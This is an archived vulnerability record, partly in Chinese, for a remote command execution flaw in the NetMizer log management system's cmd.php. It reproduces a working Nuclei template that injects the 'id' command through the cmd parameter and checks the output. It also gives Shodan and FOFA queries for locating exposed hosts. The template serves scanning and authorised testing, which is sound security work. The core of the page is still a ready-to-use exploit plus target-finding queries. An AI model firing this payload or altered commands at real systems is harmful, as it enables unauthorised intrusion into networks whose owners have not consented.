---
title: 'netmizer-cmd-rce: NetMizer LogManagement System cmd.php - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: NetMizer
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/netmizer/netmizer-cmd-rce.yaml
biupoc_url: https://poc.biu.life/ti/spIHKgILSnX6ogIlrjO6kswC6V3TnETHxzorokHs9aMVIaDidImV83LjifULjg_65QrXUIOMjVRIGIR-qEQgPCPHeiscbx4ik2lYIvZZaHwGJkqygY-Q41-wRtsge3np4Vc
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/netmizer/netmizer-cmd-rce.yaml
---

# netmizer-cmd-rce: NetMizer LogManagement System cmd.php - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/spIHKgILSnX6ogIlrjO6kswC6V3TnETHxzorokHs9aMVIaDidImV83LjifULjg_65QrXUIOMjVRIGIR-qEQgPCPHeiscbx4ik2lYIvZZaHwGJkqygY-Q41-wRtsge3np4Vc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：NetMizer
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Remote Command Execution vulnerability in the NetMizer log management system cmd.php, and the attacker can execute the command by passing in the cmd parameter.

## PoC

```yaml
id: netmizer-cmd-rce

info:
  name: NetMizer LogManagement System cmd.php - Remote Code Execution
  author: DhiyaneshDk
  severity: critical
  description: |
    Remote Command Execution vulnerability in the NetMizer log management system cmd.php, and the attacker can execute the command by passing in the cmd parameter.
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/NetMizer%20%E6%97%A5%E5%BF%97%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20cmd.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-78
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"NetMizer"
    fofa-query: title="NetMizer 日志管理系统"
  tags: netmizer,cmd,rce,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/data/manage/cmd.php?cmd=id"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - 'uid=(\d+)\(.*?\) gid=(\d+)\(.*?\) groups=([\d,]+)\(.*?\)'

      - type: word
        part: header
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 4a0a004730450221009abb529fe038e809ac220485def80d46609d1c89eed53446e00752a5ffac3ede02204635d301e58e2fdb37b71350a68196aabf32d23a059ebb68759c7aab16e47d39:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_netmizer-cmd-rce-netmizer-logmanagement-system-cmd-php-remote-code-execution.yaml`](../../pocs/2025/2025_netmizer-cmd-rce-netmizer-logmanagement-system-cmd-php-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/netmizer/netmizer-cmd-rce.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/netmizer/netmizer-cmd-rce.yaml
